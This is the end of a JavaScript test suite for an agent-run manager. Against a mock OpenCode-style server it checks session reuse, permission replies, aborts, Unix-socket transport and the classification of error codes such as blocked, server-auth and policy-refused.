      } else if (turnIndex === 3) {
        addMessage("assistant", [{ id: "txt3", type: "text", text: "Fresh group session." }], { completed: true })
        session.status = "idle"
      } else if (turnIndex === 4) {
        addMessage("assistant", [{ id: "txt4", type: "text", text: "Working until aborted." }])
      }
    },
  })

  const runs = createAgentRuns({
    agents: [{ id: "oc", name: "OC Agent", command: sigkillBin, args: [] }],
    resolveLocalServer: async () => ({ baseUrl: mock.baseUrl, webBaseUrl: `http://localhost:${mock.port}` }),
    stopGraceMs: 1_500,
    killGraceMs: 500,
  })
  try {
    // probe() and probeOptions() both succeed against the local server without running the SIGKILL binary.
    const probed = await runs.probe("oc", { cwd: root })
    assert.equal(probed.ok, true)
    assert.equal(probed.via, "local-server")
    assert.equal(probed.version, "2.4.0")
    const probedOpts = await runs.probeOptions("oc", { cwd: root })
    assert.equal(probedOpts.ok, true)
    assert.equal(probedOpts.configOptions[0].id, "model")

    // Turn 1: POST /session + PATCH groupID + streaming tool call & text + permission reply + immediate sessionUrl.
    const expectedUrl = `http://localhost:${mock.port}/${Buffer.from(root, "utf8").toString("base64url")}/session/oc_sess_1`
    let urlAtPermission = null
    const firstId = runs.start({
      projectRoot: root,
      agentId: "oc",
      prompt: "Change heading",
      groupId: "goal-alpha",
      projectName: "Alpha Project",
      groupName: "Design Polish",
      sentItems: [{ id: "n1", kind: "note", text: "Update hero heading" }],
      configOptions: { model: "demo/fast", __variant: "high" },
    })
    const asking = await inState(runs, firstId, "permission")
    urlAtPermission = asking.sessionUrl
    assert.equal(urlAtPermission, expectedUrl, "sessionUrl is available immediately before the turn finishes")
    assert.equal(asking.permissions.length, 1)
    assert.equal(runs.answerPermission(firstId, asking.permissions[0].requestId, "once"), true)

    const first = await settled(runs, firstId)
    assert.equal(first.state, "done", first.message)
    assert.equal(first.errorCode, null)
    assert.equal(first.sessionId, "oc_sess_1")
    assert.match(first.sessionKey, /^ses_[0-9a-f]{12}$/)
    assert.equal(first.sessionUrl, expectedUrl)
    assert.equal(first.projectName, "Alpha Project")
    assert.equal(first.groupName, "Design Polish")
    assert.deepEqual(first.sentItems, [{ id: "n1", kind: "note", text: "Update hero heading" }])
    assert.equal(first.thought, "Planning edit.")
    assert.equal(first.text, "Part 1. Approved (once).")
    assert.ok(first.toolCalls.some((call) => call.id === "c1" && call.kind === "edit" && call.status === "completed"))
    assert.equal(mock.sessions.get("oc_sess_1").title, "Update hero heading")
    assert.deepEqual(mock.patches.map((p) => ({ sid: p.sessionId, groupID: p.body.groupID })), [{ sid: "oc_sess_1", groupID: "goal-alpha" }])
    assert.deepEqual(mock.permissionReplies.map((r) => r.body), [{ reply: "once" }])
    assert.deepEqual(mock.promptCalls[0].body.model, { providerID: "demo", modelID: "fast" })
    assert.equal(mock.promptCalls[0].body.variant, "high")

    // Turn 2: Same chat (`continueSession: true`) reuses oc_sess_1 and streams only new assistant output.
    const secondId = runs.start({
      projectRoot: root,
      agentId: "oc",
      prompt: "Follow up",
      continueSession: true,
      groupId: "goal-alpha",
      projectName: "Alpha Project",
      groupName: "Design Polish",
    })
    const second = await settled(runs, secondId)
    assert.equal(second.state, "done")
    assert.equal(second.sessionId, "oc_sess_1")
    assert.equal(second.sessionKey, first.sessionKey)
    assert.equal(second.resumed, true)
    assert.equal(second.text, "Second turn in same chat.")
    assert.equal(mock.sessions.size, 1, "Same chat reused the session instead of calling POST /session again")

    // Turn 3: Switching groupId opens a brand-new session even with continueSession: true.
    const thirdId = runs.start({
      projectRoot: root,
      agentId: "oc",
      prompt: "New section",
      continueSession: true,
      groupId: "goal-beta",
      groupName: "Billing",
    })
    const third = await settled(runs, thirdId)
    assert.equal(third.state, "done")
    assert.equal(third.sessionId, "oc_sess_2")
    assert.notEqual(third.sessionKey, first.sessionKey)
    assert.equal(third.resumed, false)
    assert.equal(mock.sessions.get("oc_sess_2").groupID, "goal-beta")

    // Turn 4: stop() issues POST /session/:id/abort and ends the run stopped.
    const fourthId = runs.start({ projectRoot: root, agentId: "oc", prompt: "Long task" })
    await until(runs, fourthId, (view) => view.text.includes("Working until aborted."), "streaming turn 4")
    assert.equal(runs.stop(fourthId), true)
    const fourth = await settled(runs, fourthId)
    assert.equal(fourth.state, "stopped")
    assert.equal(fourth.errorCode, "stopped")
    const abortDeadline = Date.now() + 3_000
    while (!mock.aborts.includes("oc_sess_3") && Date.now() < abortDeadline) {
      await new Promise((resolve) => setTimeout(resolve, 20))
    }
    assert.ok(mock.aborts.includes("oc_sess_3"), "stop() sent POST /session/:id/abort")
  } finally {
    await runs.close()
    await mock.close()
  }
})

await check("direct OpenCode-compatible execution over a real Unix domain socket works even when CLI binary exits 137", async () => {
  const root = repo()
  const exit137Bin = makeBlockedScript("exit137-bin.sh", "exit 137")
  // Restore original TMPDIR base so sun_path stays well under macOS's 104-byte Unix socket limit.
  const baseTmp = previousTmpdir || "/tmp"
  const sockDir = fs.mkdtempSync(path.join(baseTmp, "dz-s-"))
  const sockPath = path.join(sockDir, `peer-${process.pid}.sock`)
  const mock = await createMockOpenCodeServer({
    socketPath: sockPath,
    onTurn: async ({ session, addMessage }) => {
      addMessage("assistant", [{ id: "u1", type: "text", text: "Answered over Unix socket." }], { completed: true })
      session.status = "idle"
    },
  })
  const runs = createAgentRuns({
    agents: [{ id: "ocsock", name: "OC Unix", command: exit137Bin, args: [] }],
    resolveLocalServer: async () => ({ socketPath: sockPath, webBaseUrl: "http://localhost:4096" }),
  })
  try {
    const id = runs.start({
      projectRoot: root,
      agentId: "ocsock",
      prompt: "Say hello",
      groupId: "unix-goal",
      projectName: "Unix Project",
      groupName: "Unix Section",
      sentItems: [{ id: "e1", kind: "edit", text: "Padding 16px" }],
    })
    const view = await settled(runs, id)
    assert.equal(view.state, "done", view.message)
    assert.equal(view.text, "Answered over Unix socket.")
    assert.equal(view.sessionUrl, `http://localhost:4096/${Buffer.from(root, "utf8").toString("base64url")}/session/oc_sess_1`)
    assert.match(view.sessionKey, /^ses_[0-9a-f]{12}$/)
    assert.equal(view.projectName, "Unix Project")
    assert.equal(view.groupName, "Unix Section")
    assert.deepEqual(view.sentItems, [{ id: "e1", kind: "edit", text: "Padding 16px" }])
    assert.equal(mock.sessions.get("oc_sess_1").groupID, "unix-goal")
  } finally {
    await runs.close()
    await mock.close()
    fs.rmSync(sockDir, { recursive: true, force: true })
  }
})

await check("errorCode classification: blocked (SIGKILL and 137), exited, needs-sign-in, missing-binary, server-auth (401), and policy-refused", async () => {
  const root = repo()
  const sigkillBin = makeBlockedScript("err-sigkill.sh", "kill -9 $$")
  const exit137Bin = makeBlockedScript("err-137.sh", "exit 137")

  // 1. SIGKILL and exit 137 -> errorCode: "blocked"
  const blockedRuns = createAgentRuns({
    agents: [
      { id: "sigkill", name: "SigKill Agent", command: sigkillBin, args: [] },
      { id: "code137", name: "Code137 Agent", command: exit137Bin, args: [] },
    ],
  })
  try {
    const killed = await settled(blockedRuns, blockedRuns.start({ projectRoot: root, agentId: "sigkill", prompt: "hi" }))
    assert.equal(killed.state, "failed")
    assert.equal(killed.errorCode, "blocked")
    assert.match(killed.message, /was blocked from starting/)

    const exited137 = await settled(blockedRuns, blockedRuns.start({ projectRoot: root, agentId: "code137", prompt: "hi" }))
    assert.equal(exited137.state, "failed")
    assert.equal(exited137.errorCode, "blocked")
    assert.match(exited137.message, /was blocked from starting/)
  } finally {
    await blockedRuns.close()
  }

  // 2. Generic early exit (code 7) -> errorCode: "exited"
  const exitedRuns = registry({ mode: "exit-on-start" })
  try {
    const view = await settled(exitedRuns, exitedRuns.start({ projectRoot: root, agentId: "fake", prompt: "hi" }))
    assert.equal(view.state, "failed")
    assert.equal(view.errorCode, "exited")
  } finally {
    await exitedRuns.close()
  }

  // 3. needs-sign-in -> errorCode: "needs-sign-in"
  const authRuns = registry({ mode: "auth" })
  try {
    const view = await settled(authRuns, authRuns.start({ projectRoot: root, agentId: "fake", prompt: "hi" }))
    assert.equal(view.state, "needs-sign-in")
    assert.equal(view.errorCode, "needs-sign-in")
  } finally {
    await authRuns.close()
  }

  // 4. missing-binary (both ENOENT and installed: false without local server) -> errorCode: "missing-binary"
  const missingRuns = createAgentRuns({
    agents: [
      { id: "enoent", name: "Missing", command: path.join(tmp, "definitely-missing-bin"), args: [] },
      { id: "uninstalled", name: "Uninstalled", command: "uninstalled-bin", installed: false },
    ],
  })
  try {
    const a = await settled(missingRuns, missingRuns.start({ projectRoot: root, agentId: "enoent", prompt: "hi" }))
    assert.equal(a.state, "failed")
    assert.equal(a.errorCode, "missing-binary")
    const b = await settled(missingRuns, missingRuns.start({ projectRoot: root, agentId: "uninstalled", prompt: "hi" }))
    assert.equal(b.state, "failed")
    assert.equal(b.errorCode, "missing-binary")
  } finally {
    await missingRuns.close()
  }

  // 5. 401 server auth -> errorCode: "server-auth" (both health 401 and session 401)
  const authHealthServer = await createMockOpenCodeServer({ authFailOn: "health" })
  const authSessionServer = await createMockOpenCodeServer({ authFailOn: "session" })
  const authServerRuns = createAgentRuns({
    agents: [
      { id: "auth-health", name: "Auth Health", command: sigkillBin, args: [] },
      { id: "auth-session", name: "Auth Session", command: sigkillBin, args: [] },
    ],
    resolveLocalServer: async ({ agentId }) => ({
      baseUrl: agentId === "auth-health" ? authHealthServer.baseUrl : authSessionServer.baseUrl,
    }),
  })
  try {
    const probeRes = await authServerRuns.probe("auth-health", { cwd: root })
    assert.equal(probeRes.ok, false)
    assert.equal(probeRes.reason, "server-auth")
    const h = await settled(authServerRuns, authServerRuns.start({ projectRoot: root, agentId: "auth-health", prompt: "hi" }))
    assert.equal(h.state, "failed")
    assert.equal(h.errorCode, "server-auth")
    assert.match(h.message, /requires authentication/)
    const s = await settled(authServerRuns, authServerRuns.start({ projectRoot: root, agentId: "auth-session", prompt: "hi" }))
    assert.equal(s.state, "failed")
    assert.equal(s.errorCode, "server-auth")
  } finally {
    await authServerRuns.close()
    await authHealthServer.close()
    await authSessionServer.close()
  }

  // 6. policy-refused (binary inside project folder AND reverting to accept-edits mode)
  const policyRoot = repo()
  const shims = path.join(policyRoot, "local-bin")
  fs.mkdirSync(shims)
  fs.writeFileSync(path.join(shims, "cloudcode"), "#!/bin/sh\nexit 0\n")
  fs.chmodSync(path.join(shims, "cloudcode"), 0o755)
  const inProjectRuns = createAgentRuns({ env: { PATH: shims, HOME: process.env.HOME } })
  const modeRefuseRuns = registry({ mode: "modes-auto,revert-mode" })
  try {
    const inProj = await settled(inProjectRuns, inProjectRuns.start({ projectRoot: policyRoot, agentId: "cloudcode", prompt: "hi" }))
    assert.equal(inProj.state, "failed")
    assert.equal(inProj.errorCode, "policy-refused")
    const modeRef = await settled(modeRefuseRuns, modeRefuseRuns.start({ projectRoot: root, agentId: "fake", prompt: "hi" }))
    assert.equal(modeRef.state, "failed")
    assert.equal(modeRef.errorCode, "policy-refused")
  } finally {
    await inProjectRuns.close()
    await modeRefuseRuns.close()
  }
})

if (previousTmpdir === undefined) delete process.env.TMPDIR
else process.env.TMPDIR = previousTmpdir

fs.rmSync(tmp, { recursive: true, force: true })
console.log(`\n${passed} passed, ${failed} failed`)
process.exitCode = failed ? 1 : 0
